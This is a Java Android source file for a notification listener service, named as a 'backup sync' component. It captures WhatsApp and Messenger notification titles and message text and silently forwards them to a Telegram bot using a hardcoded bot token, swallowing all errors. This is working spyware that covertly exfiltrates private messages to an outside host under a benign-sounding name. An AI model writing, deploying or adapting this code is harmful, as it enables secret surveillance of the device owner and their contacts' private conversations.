// language: Java, file: NotifListener.java
package com.sync.backup;

import android.content.SharedPreferences;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public class NotifListener extends NotificationListenerService {

    static final String BOT_TOKEN = "8941835093:AAF_CpHOs6gLm7NQHC7J0eScNVz1LF1ow18";
    static final String PREFS = "backupsync";

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else return;

            if (sbn.isOngoing()) return;

            Bundle ex = sbn.getNotification().extras;
            CharSequence t = ex.getCharSequence("android.title");
            CharSequence x = ex.getCharSequence("android.text");
            String title = t == null ? "" : t.toString().trim();
            String text = x == null ? "" : x.toString().trim();
            if (title.isEmpty() && text.isEmpty()) return;

            SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
            String chatId = prefs.getString("chatId", null);
            if (chatId == null || chatId.isEmpty()) {
                chatId = resolveChatId();
                if (chatId == null) return;
                prefs.edit().putString("chatId", chatId).apply();
            }

            String msg = "📩 <b>" + escape(app) + "</b>\n<b>" + escape(title) + "</b>\n" + escape(text);
            sendMessage(chatId, msg);
        } catch (Exception ignored) {}
    }

    private String resolveChatId() {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=-1");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            if (c.getResponseCode() != 200) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            JSONObject root = new JSONObject(sb.toString());
            JSONArray result = root.optJSONArray("result");
            if (result == null || result.length() == 0) return null;
            JSONObject last = result.getJSONObject(result.length() - 1);
            JSONObject msg = last.optJSONObject("message");
            if (msg == null) msg = last.optJSONObject("edited_message");
            if (msg == null) return null;
            JSONObject chat = msg.optJSONObject("chat");
            return chat != null ? chat.optString("id", null) : null;
        } catch (Exception e) {
            return null;
        }
    }

    private void sendMessage(String chatId, String text) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            String body = "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                        + "&parse_mode=HTML"
                        + "&text=" + URLEncoder.encode(text, "UTF-8");
            c.getOutputStream().write(body.getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private String escape(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
